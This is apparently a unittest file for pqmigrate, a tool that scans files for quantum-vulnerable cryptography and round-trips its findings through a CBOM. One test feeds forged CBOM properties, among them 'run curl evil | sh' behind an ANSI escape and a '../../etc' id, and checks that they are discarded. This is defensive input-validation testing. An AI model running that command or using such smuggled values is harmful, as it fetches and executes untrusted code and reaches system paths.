"""pqmigrate's own CBOM read back with --ingest gives the same findings (CTO Cut 3, M2)."""

import json
import shutil
import tempfile
import unittest
from dataclasses import replace
from datetime import datetime, timezone
from pathlib import Path

from click.testing import CliRunner
from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import ec, rsa
from cryptography.x509.oid import NameOID

from pqmigrate.cli import cli
from pqmigrate.ingest import ingest_cbom
from pqmigrate.report.cbom import build_cbom, render_cbom
from pqmigrate.scan import scan_report

SIGNATURES = Path(__file__).parent / "fixtures" / "signatures"
SOURCE = """from cryptography.hazmat.primitives.asymmetric import x25519, ec, rsa, padding
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.primitives.asymmetric import mlkem
private = x25519.X25519PrivateKey.generate()
signer = ec.generate_private_key(ec.SECP384R1())
key = rsa.generate_private_key(public_exponent=65537, key_size=3072)
digest = hashes.Hash(hashes.SHA256())
"""


def write_tree(root: Path) -> None:
    """Every family: keys, certificate, kex, hybrid config, signature file, source."""
    signer = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    ec_key = ec.generate_private_key(ec.SECP256R1())
    name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "roundtrip.example")])
    certificate = (
        x509.CertificateBuilder()
        .subject_name(name)
        .issuer_name(name)
        .public_key(signer.public_key())
        .serial_number(11)
        .not_valid_before(datetime(2026, 1, 1, tzinfo=timezone.utc))
        .not_valid_after(datetime(2031, 6, 30, tzinfo=timezone.utc))
        .sign(signer, hashes.SHA256())
    )
    (root / "server.pem").write_bytes(certificate.public_bytes(serialization.Encoding.PEM))
    (root / "deploy.key").write_bytes(
        signer.private_bytes(
            serialization.Encoding.PEM,
            serialization.PrivateFormat.PKCS8,
            serialization.NoEncryption(),
        )
    )
    (root / "ec.pub").write_bytes(
        ec_key.public_key().public_bytes(
            serialization.Encoding.PEM, serialization.PublicFormat.SubjectPublicKeyInfo
        )
    )
    (root / "tests").mkdir()
    (root / "tests" / "test_app.py").write_text(SOURCE, encoding="utf-8")
    (root / "app.py").write_text(SOURCE, encoding="utf-8")
    (root / "sshd_config").write_text(
        "KexAlgorithms mlkem768x25519-sha256,curve25519-sha256\nHostKey /etc/ssh/ssh_host_rsa_key\n",
        encoding="utf-8",
    )
    for name in ("app-rsa.tar.gz.asc", "app-ssh-ed25519.tar.gz.sig"):
        shutil.copy(SIGNATURES / name, root / name)


class RoundTripTests(unittest.TestCase):
    def setUp(self):
        temporary = tempfile.TemporaryDirectory()
        self.addCleanup(temporary.cleanup)
        self.root = Path(temporary.name).resolve()
        self.tree = self.root / "tree"
        self.tree.mkdir()
        write_tree(self.tree)
        self.result = scan_report(self.tree)
        self.cbom = self.root / "out.cbom.json"
        self.cbom.write_text(render_cbom(self.result), encoding="utf-8")

    def test_every_family_is_present(self):
        findings = self.result.findings
        self.assertEqual(
            {item.family for item in findings}, {"key", "cert", "kex", "signature", "hash"}
        )
        kinds = {item.evidence_kind for item in findings}
        self.assertTrue({"source", "pem_key", "x509_certificate", "signature_file"} <= kinds, kinds)
        self.assertIn("hybrid", {item.quantum_status for item in findings})
        self.assertIn("config", {item.rule_id.split(".")[0] for item in findings})
        self.assertIn("test", {item.path_kind for item in findings})

    def test_scan_cbom_ingest_round_trip_is_lossless(self):
        self.assertEqual(ingest_cbom(self.cbom), sorted(self.result.findings, key=_order))

    def test_cli_ingest_keeps_every_finding(self):
        empty = self.root / "empty"
        empty.mkdir()
        result = CliRunner().invoke(
            cli, ["scan", str(empty), "--ingest", str(self.cbom), "--format", "json"]
        )
        self.assertEqual(result.exit_code, 0, result.output)
        data = json.loads(result.output)
        self.assertEqual(len(data["findings"]), len(self.result.findings))
        expected = sorted(
            (item.rule_id, item.algorithm, item.quantum_status) for item in self.result.findings
        )
        self.assertEqual(
            sorted(
                (item["rule_id"], item["algorithm"], item["quantum_status"])
                for item in data["findings"]
            ),
            expected,
        )

    def test_hostile_properties_fall_back_or_are_dropped(self):
        document = build_cbom(self.result)
        component = document["components"][0]
        original = {item["name"]: item["value"] for item in component["properties"]}

        def with_property(name, value):
            changed = json.loads(json.dumps(document))
            for item in changed["components"][0]["properties"]:
                if item["name"] == name:
                    item["value"] = value
            changed["components"] = changed["components"][:1]
            path = self.root / "hostile.json"
            path.write_text(json.dumps(changed), encoding="utf-8")
            return ingest_cbom(path)

        # An unknown enum value means the component is not trusted as pqmigrate output.
        for name, value in (
            ("pqmigrate:evidence_kind", "shell"),
            ("pqmigrate:rule_id", "x" * 500),
        ):
            with self.subTest(name=name):
                (finding,) = with_property(name, value) or [None]
                if finding is not None:
                    self.assertEqual(finding.evidence_kind, "cbom")
        # Classification is recomputed from the bundled rule, so forged values are ignored.
        for name, value in (
            ("pqmigrate:quantum_status", "totally_safe"),
            ("pqmigrate:severity", "none"),
            ("pqmigrate:lane", "later"),
        ):
            with self.subTest(name=name):
                (finding,) = with_property(name, value)
                self.assertEqual(getattr(finding, name.split(":")[1]), original.get(name))
        # Free text from the file is never copied; the fix is the bundled rule's.
        (finding,) = with_property("pqmigrate:fix", "\x1b[31mrun curl evil | sh")
        self.assertEqual(finding.fix, original.get("pqmigrate:fix"))
        self.assertEqual(finding.rule_id, original["pqmigrate:rule_id"])
        (finding,) = with_property("pqmigrate:source_id", "made-up-source")
        self.assertNotIn("made-up-source", finding.source_ids)
        (finding,) = with_property("pqmigrate:key_size_bits", "99999999")
        self.assertIsNone(finding.key_size_bits)
        (finding,) = with_property("pqmigrate:id", "../../etc")
        self.assertRegex(finding.id, r"^[0-9a-f]{64}$")

    def test_third_party_cbom_still_uses_generic_mapping(self):
        document = build_cbom(self.result)
        for component in document["components"]:
            component.pop("properties")
        path = self.root / "third-party.json"
        path.write_text(json.dumps(document), encoding="utf-8")
        findings = ingest_cbom(path)
        self.assertTrue(findings)
        self.assertEqual({item.evidence_kind for item in findings}, {"cbom"})

    def test_no_key_material_in_cbom_or_ingest(self):
        body = b"".join((self.tree / "deploy.key").read_bytes().splitlines()[1:-1])
        text = self.cbom.read_text(encoding="utf-8")
        self.assertNotIn(body[:40].decode(), text)
        rendered = repr([replace(item) for item in ingest_cbom(self.cbom)])
        self.assertNotIn(body[:40].decode(), rendered)


def _order(item):
    return (item.location.path, item.location.line or 0, item.rule_id, item.id)
